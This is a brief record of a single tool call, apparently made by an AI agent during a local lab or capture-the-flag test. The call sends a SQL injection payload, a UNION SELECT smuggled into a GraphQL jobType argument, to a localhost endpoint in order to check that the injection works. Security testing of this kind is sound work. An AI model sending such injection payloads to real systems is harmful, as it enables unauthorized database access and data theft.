# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 200 with data array containing injected result confirms UNION works with 1 column","directly_call_identifier":"sqli_union_col1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

